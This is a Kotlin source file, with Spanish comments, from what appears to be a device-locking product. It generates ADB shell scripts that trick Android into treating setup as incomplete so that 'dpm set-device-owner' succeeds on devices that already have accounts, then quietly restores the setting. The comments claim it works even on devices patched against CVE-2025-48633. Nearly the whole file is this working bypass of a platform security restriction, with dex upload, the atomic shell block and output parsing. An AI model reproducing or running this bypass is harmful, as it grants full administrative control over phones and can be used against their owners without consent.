package com.ejemplo.locksuite.provisioning.adb

import java.util.Locale

/**
 * Bypass atómico `Setup-State` (`IDevicePolicyManager.forceUpdateUserSetupComplete(0)`)
 * portado desde el instalador web (`admin-backend/public/installer/js/bypass-logic.js` `v2.2.1`).
 *
 * Lógica pura sin dependencias `android.*` para poder probarse en JVM.
 *
 * En Android 12–17 (API 31–37), `SHELL_UID` conserva `MANAGE_PROFILE_AND_DEVICE_OWNERS` y
 * `forceUpdateUserSetupComplete(int)` no exige `ro.debuggable=1`. Cuando hay cuentas activas,
 * ejecutar `put 0 -> SetupHelper 0 -> dpm set-device-owner -> put ORIG -> SetupHelper 0 -> rm`
 * en una sola transacción shell atómica permite activar Device Owner sin deshabilitar apps,
 * sin borrar cuentas y sin reiniciar, incluso en equipos parcheados contra `CVE-2025-48633`.
 */
object SetupStateBypassScript {
    const val DEFAULT_DEX_PATH = "/data/local/tmp/.locksuite_setup_helper.dex"
    const val CVE_2025_48633_PATCH_DATE = "2025-12-01"
    const val MAX_BASE64_CHUNK_CHARS = 1600

    private val VALID_PKG_RE = Regex("^[a-zA-Z][a-zA-Z0-9_]*(\\.[a-zA-Z0-9_]+)+$")
    private val VALID_DEX_PATH_RE = Regex("^/data/local/tmp/[a-zA-Z0-9._-]+$")
    private val VALID_ADMIN_COMPONENT_RE = Regex("^[a-zA-Z0-9_./\\$]+$")
    private val PATCH_DATE_RE = Regex("^(\\d{4}-\\d{2}-\\d{2})")
    private val B64_ALPHABET = "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/"

    enum class DpmErrorKind {
        SUCCESS,
        OWNER_ALREADY_SET,
        ACCOUNTS_PRESENT,
        MULTIPLE_USERS,
        UNKNOWN_ADMIN,
        SECURITY_RESTRICTION,
        CANT_SET_OWNER,
        UNSUPPORTED_DEVICE,
        UNKNOWN
    }

    enum class Stage {
        PUT0_FAIL,
        HELPER_FAIL,
        DPM_ATTEMPTED,
        UNKNOWN
    }

    data class ParsedSetupBypass(
        val ok: Boolean,
        val orig: String,
        val stage: Stage,
        val put0: String,
        val f1: String,
        val f1Ok: Boolean,
        val f2: String,
        val f2Ok: Boolean,
        val restorePut: String,
        val dpmRc: Int,
        val dpmOutput: String,
        val dpmKind: DpmErrorKind,
        val restoredOk: Boolean,
        val isXiaomiSecurityBlock: Boolean,
        val rawOutput: String
    )

    fun canUseSetupStateBypass(sdkInt: Int): Boolean = sdkInt >= 31

    fun isCve202548633Patched(sdkInt: Int, securityPatch: String): Boolean {
        if (sdkInt >= 36) return true
        if (sdkInt >= 33) {
            val match = PATCH_DATE_RE.find(securityPatch.trim())
            if (match != null && match.groupValues[1] >= CVE_2025_48633_PATCH_DATE) {
                return true
            }
        }
        return false
    }

    /** Codificador Base64 puro compatible con API 24+ y JVM estándar (sin `android.util.Base64`). */
    fun encodeBase64Pure(bytes: ByteArray): String {
        if (bytes.isEmpty()) return ""
        val out = StringBuilder(((bytes.size + 2) / 3) * 4)
        var i = 0
        while (i < bytes.size) {
            val b0 = bytes[i].toInt() and 0xFF
            val hasB1 = i + 1 < bytes.size
            val hasB2 = i + 2 < bytes.size
            val b1 = if (hasB1) bytes[i + 1].toInt() and 0xFF else 0
            val b2 = if (hasB2) bytes[i + 2].toInt() and 0xFF else 0

            val triple = (b0 shl 16) or (b1 shl 8) or b2
            out.append(B64_ALPHABET[(triple ushr 18) and 0x3F])
            out.append(B64_ALPHABET[(triple ushr 12) and 0x3F])
            out.append(if (hasB1) B64_ALPHABET[(triple ushr 6) and 0x3F] else '=')
            out.append(if (hasB2) B64_ALPHABET[triple and 0x3F] else '=')
            i += 3
        }
        return out.toString()
    }

    /**
     * Genera la secuencia de comandos shell para subir `setup-helper.dex` en fragmentos seguros
     * (< `AdbProtocol.MAX_DATA` = 4096 B por trama `A_OPEN`).
     */
    fun buildDexUploadCommands(
        dexBytes: ByteArray,
        dexPath: String = DEFAULT_DEX_PATH
    ): List<String> {
        require(dexBytes.isNotEmpty()) { "dexBytes vacío" }
        val cleanDex = dexPath.trim()
        require(VALID_DEX_PATH_RE.matches(cleanDex)) { "dexPath inválido: $cleanDex" }
        val b64Path = "$cleanDex.b64"
        val b64 = encodeBase64Pure(dexBytes)

        val cmds = mutableListOf<String>()
        cmds.add("rm -f '$cleanDex' '$b64Path' 2>/dev/null || true")
        var offset = 0
        while (offset < b64.length) {
            val end = minOf(offset + MAX_BASE64_CHUNK_CHARS, b64.length)
            val chunk = b64.substring(offset, end)
            cmds.add("printf '%s' '$chunk' >> '$b64Path'")
            offset = end
        }
        cmds.add(
            "base64 -d '$b64Path' > '$cleanDex' 2>/dev/null; " +
                "rm -f '$b64Path' 2>/dev/null || true; " +
                "chmod 0444 '$cleanDex' 2>/dev/null || true; " +
                "if [ -s '$cleanDex' ]; then printf 'LS_DEX_OK\\n'; else printf 'LS_DEX_FAIL\\n'; fi"
        )
        return cmds
    }

    /**
     * Construye el bloque POSIX sh atómico exacto de `bypass-logic.js` `v2.2.1`.
     * NUNCA emitir `;` inmediatamente después de `then`, `else` o `do` (error fatal en `mksh`).
     */
    fun buildAtomicSetupBypassCommand(
        packageName: String,
        adminComponent: String,
        dexPath: String = DEFAULT_DEX_PATH,
        userId: Int = 0
    ): String {
        val cleanPkg = packageName.trim()
        val cleanAdminComp = adminComponent.trim()
        val cleanDex = dexPath.trim()
        require(VALID_PKG_RE.matches(cleanPkg)) { "packageName inválido: $cleanPkg" }
        require(VALID_ADMIN_COMPONENT_RE.matches(cleanAdminComp)) { "adminComponent inválido: $cleanAdminComp" }
        require(VALID_DEX_PATH_RE.matches(cleanDex)) { "dexPath inválido: $cleanDex" }
        require(userId >= 0) { "userId inválido: $userId" }

        val rawClass = if (cleanAdminComp.contains('/')) {
            cleanAdminComp.substringAfter('/')
        } else {
            cleanAdminComp
        }
        val shortClass = when {
            rawClass.startsWith('.') -> rawClass
            rawClass.startsWith("$cleanPkg.") -> rawClass.removePrefix(cleanPkg)
            else -> ".$rawClass"
        }
        val fullClass = if (rawClass.startsWith('.')) "$cleanPkg$rawClass" else rawClass
        val compShort = "$cleanPkg/$shortClass"
        val compFull = "$cleanPkg/$fullClass"

        val dpmBlock =
            "if [ \"\$F1_RC\" -eq 0 ] && [ \"\$F1_OK\" -eq 1 ]; then" +
                " printf 'LS_STAGE=DPM_ATTEMPTED\\n';" +
                " DPM_BIN=\"dpm\";" +
                " DPM_OUT=\$(dpm set-device-owner --user \"\$UID_VAL\" \"\$COMP_SHORT\" 2>&1); DPM_RC=\$?;" +
                " case \"\$DPM_OUT\" in *\"not found\"*|*\"No such file\"*|*\"inaccessible\"*) DPM_BIN=\"cmd device_policy\"; DPM_OUT=\$(cmd device_policy set-device-owner --user \"\$UID_VAL\" \"\$COMP_SHORT\" 2>&1); DPM_RC=\$? ;; esac;" +
                " case \"\$DPM_OUT\" in *\"Unknown admin\"*|*\"unknown admin\"*|*\"Invalid component\"*|*\"invalid component\"*) DPM_OUT=\$(\$DPM_BIN set-device-owner --user \"\$UID_VAL\" \"\$COMP_FULL\" 2>&1); DPM_RC=\$? ;; esac;" +
                "else" +
                " printf 'LS_STAGE=HELPER_FAIL\\n';" +
                "fi"

        return listOf(
            "trap '' HUP",
            "DEX='$cleanDex'",
            "chmod 0444 \"\$DEX\" 2>/dev/null || true",
            "UID_VAL='$userId'",
            "COMP_SHORT='$compShort'",
            "COMP_FULL='$compFull'",
            "ORIG=\$(settings --user \"\$UID_VAL\" get secure user_setup_complete 2>/dev/null | tr -d '\\r\\n')",
            "[ \"\$ORIG\" = \"0\" ] || ORIG=\"1\"",
            "printf 'LS_ORIG=%s\\n' \"\$ORIG\"",
            "PUT0=\$(settings --user \"\$UID_VAL\" put secure user_setup_complete 0 2>&1); PUT0_RC=\$?",
            "PUT0_FLAT=\$(printf '%s' \"\$PUT0\" | tr '\\r\\n' '  ')",
            "printf 'LS_PUT0_RC=%s\\nLS_PUT0=%s\\n' \"\$PUT0_RC\" \"\$PUT0_FLAT\"",
            "case \"\$PUT0\" in *[Ee]xception*|*[Ee]rror*|*[Dd]enied*|*SECURITY*) PUT0_BAD=1 ;; *) PUT0_BAD=0 ;; esac",
            "if [ \"\$PUT0_RC\" -ne 0 ] || [ \"\$PUT0_BAD\" -eq 1 ]; then printf 'LS_STAGE=PUT0_FAIL\\n'; rm -f \"\$DEX\" 2>/dev/null || true; exit 0; fi",
            "F1=\$(CLASSPATH=\"\$DEX\" app_process /system/bin com.locksuite.SetupHelper \"\$UID_VAL\" 2>&1); F1_RC=\$?",
            "F1_FLAT=\$(printf '%s' \"\$F1\" | tr '\\r\\n' '  ')",
            "case \"\$F1\" in *\"LOCKSUITE_SETUP_OK:\$UID_VAL\"*) F1_OK=1 ;; *) F1_OK=0 ;; esac",
            "printf 'LS_F1_RC=%s\\nLS_F1_OK=%s\\nLS_F1=%s\\n' \"\$F1_RC\" \"\$F1_OK\" \"\$F1_FLAT\"",
            "DPM_RC=1; DPM_OUT=\"\"",
            dpmBlock,
            "PUT1=\$(settings --user \"\$UID_VAL\" put secure user_setup_complete \"\$ORIG\" 2>&1); PUT1_RC=\$?",
            "PUT1_FLAT=\$(printf '%s' \"\$PUT1\" | tr '\\r\\n' '  ')",
            "F2=\$(CLASSPATH=\"\$DEX\" app_process /system/bin com.locksuite.SetupHelper \"\$UID_VAL\" 2>&1); F2_RC=\$?",
            "F2_FLAT=\$(printf '%s' \"\$F2\" | tr '\\r\\n' '  ')",
            "case \"\$F2\" in *\"LOCKSUITE_SETUP_OK:\$UID_VAL\"*) F2_OK=1 ;; *) F2_OK=0 ;; esac",
            "printf 'LS_RESTORE_PUT_RC=%s\\nLS_RESTORE_PUT=%s\\n' \"\$PUT1_RC\" \"\$PUT1_FLAT\"",
            "printf 'LS_F2_RC=%s\\nLS_F2_OK=%s\\nLS_F2=%s\\n' \"\$F2_RC\" \"\$F2_OK\" \"\$F2_FLAT\"",
            "printf 'LS_DPM_RC=%s\\nLS_DPM_BEGIN\\n%s\\nLS_DPM_END\\n' \"\$DPM_RC\" \"\$DPM_OUT\"",
            "rm -f \"\$DEX\" 2>/dev/null || true"
        ).joinToString("; ")
    }

    fun buildEmergencySetupRestoreCommand(
        dexPath: String = DEFAULT_DEX_PATH,
        userId: Int = 0,
        origValue: String = "1"
    ): String {
        val cleanDex = dexPath.trim()
        require(VALID_DEX_PATH_RE.matches(cleanDex)) { "dexPath inválido: $cleanDex" }
        require(userId >= 0) { "userId inválido: $userId" }
        val safeOrig = if (origValue == "0") "0" else "1"
        return "settings --user $userId put secure user_setup_complete $safeOrig >/dev/null 2>&1 || true; " +
            "if [ -f '$cleanDex' ]; then CLASSPATH='$cleanDex' app_process /system/bin com.locksuite.SetupHelper $userId >/dev/null 2>&1 || true; fi; " +
            "rm -f '$cleanDex' '$cleanDex.b64' 2>/dev/null || true"
    }

    fun classifyDpmError(rawOutput: String): DpmErrorKind {
        val low = rawOutput.lowercase(Locale.ROOT)
        if (low.isBlank()) return DpmErrorKind.UNKNOWN

        return when {
            low.contains("already a device owner") ||
                low.contains("device owner is already set") ||
                low.contains("is already the device owner") -> DpmErrorKind.OWNER_ALREADY_SET

            low.contains("success") ||
                low.contains("set to package") ||
                low.contains("device owner set") -> DpmErrorKind.SUCCESS

            low.contains("feature android.software.device_admin") ||
                low.contains("does not support device admin") ||
                low.contains("device admin feature") ||
                (low.contains("device_admin") &&
                    (low.contains("not supported") || low.contains("not available") || low.contains("missing"))) ||
                low.contains("device_policy service is not available") ||
                (low.contains("low ram") && low.contains("device owner")) -> DpmErrorKind.UNSUPPORTED_DEVICE

            low.contains("already some accounts") ||
                low.contains("trying to set the device owner") ||
                low.contains("accounts on the device") -> DpmErrorKind.ACCOUNTS_PRESENT

            low.contains("already several users") ||
                low.contains("non-system user") ||
                low.contains("several users on the device") -> DpmErrorKind.MULTIPLE_USERS

            low.contains("unknown admin") ||
                low.contains("not active admin") ||
                low.contains("invalid component") ||
                low.contains("illegalargumentexception") -> DpmErrorKind.UNKNOWN_ADMIN

            low.contains("securityexception") ||
                low.contains("not allowed") ||
                low.contains("permission denied") -> DpmErrorKind.SECURITY_RESTRICTION

            (low.contains("can't set package") && low.contains("as device owner")) ||
                (low.contains("cannot set") && low.contains("as device owner")) -> DpmErrorKind.CANT_SET_OWNER

            else -> DpmErrorKind.UNKNOWN
        }
    }

    fun parseAtomicSetupBypassOutput(rawOutput: String): ParsedSetupBypass {
        val raw = rawOutput.replace("\r", "")
        fun getField(name: String): String {
            val re = Regex("^$name=(.*)$", RegexOption.MULTILINE)
            return re.find(raw)?.groupValues?.get(1)?.trim().orEmpty()
        }

        val orig = getField("LS_ORIG").ifEmpty { "1" }
        val stageRaw = getField("LS_STAGE").uppercase(Locale.ROOT)
        val put0 = getField("LS_PUT0")
        val f1 = getField("LS_F1")
        val f1OkField = getField("LS_F1_OK")
        val f2 = getField("LS_F2")
        val f2OkField = getField("LS_F2_OK")
        val restorePut = getField("LS_RESTORE_PUT")
        val restorePutRcStr = getField("LS_RESTORE_PUT_RC")
        val dpmRc = getField("LS_DPM_RC").toIntOrNull() ?: -1

        val stage = when (stageRaw) {
            "PUT0_FAIL" -> Stage.PUT0_FAIL
            "HELPER_FAIL" -> Stage.HELPER_FAIL
            "DPM_ATTEMPTED" -> Stage.DPM_ATTEMPTED
            else -> Stage.UNKNOWN
        }

        val dpmOutput = Regex("LS_DPM_BEGIN\\n([\\s\\S]*?)\\nLS_DPM_END")
            .find(raw)?.groupValues?.get(1)?.trim().orEmpty()
        val dpmKind = if (stage == Stage.DPM_ATTEMPTED) classifyDpmError(dpmOutput) else DpmErrorKind.UNKNOWN

        val restorePutHasError = Regex("exception|error|denied|security", RegexOption.IGNORE_CASE)
            .containsMatchIn(restorePut) ||
            (restorePutRcStr.isNotEmpty() && (restorePutRcStr.toIntOrNull() ?: 0) != 0)
        val f1Ok = f1OkField == "1" || f1.contains("LOCKSUITE_SETUP_OK:")
        val f2Ok = f2OkField == "1" || f2.contains("LOCKSUITE_SETUP_OK:")
        val restoredOk = if (stage == Stage.PUT0_FAIL) true else (f2Ok && !restorePutHasError)

        val isXiaomiSecurityBlock = stage == Stage.PUT0_FAIL &&
            Regex("securityexception|permission|write_secure_settings|denied", RegexOption.IGNORE_CASE)
                .containsMatchIn(raw)

        val ok = stage == Stage.DPM_ATTEMPTED &&
            (dpmKind == DpmErrorKind.SUCCESS || dpmKind == DpmErrorKind.OWNER_ALREADY_SET)

        return ParsedSetupBypass(
            ok = ok,
            orig = orig,
            stage = stage,
            put0 = put0,
            f1 = f1,
            f1Ok = f1Ok,
            f2 = f2,
            f2Ok = f2Ok,
            restorePut = restorePut,
            dpmRc = dpmRc,
            dpmOutput = dpmOutput,
            dpmKind = dpmKind,
            restoredOk = restoredOk,
            isXiaomiSecurityBlock = isXiaomiSecurityBlock,
            rawOutput = raw.trim()
        )
    }
}
